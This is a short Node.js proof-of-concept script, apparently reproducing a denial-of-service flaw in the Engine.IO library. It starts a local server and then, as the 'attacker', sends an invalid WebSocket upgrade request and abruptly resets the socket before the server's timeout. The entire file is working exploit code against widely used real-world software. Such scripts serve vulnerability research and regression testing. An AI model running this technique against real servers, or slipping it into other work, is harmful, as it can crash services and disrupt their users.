const net = require("node:net");
const http = require("node:http");
const { Server } = require("engine.io");

// Start a vulnerable Engine.IO server
const engine = new Server();
const server = http.createServer();
engine.attach(server);

server.listen(3000, () => {
  console.log("Vulnerable server listening on port 3000");

  // Attacker: Send an invalid upgrade request and disconnect abruptly
  const socket = net.connect(3000, () => {
    socket.write(
      "GET / HTTP/1.1\r\n" +
      "Connection: Upgrade\r\n" +
      "Upgrade: websocket\r\n" +
      "\r\n"
    );
    // Disconnect before the 1000ms timeout
    setTimeout(() => socket.resetAndDestroy(), 10);
  });
});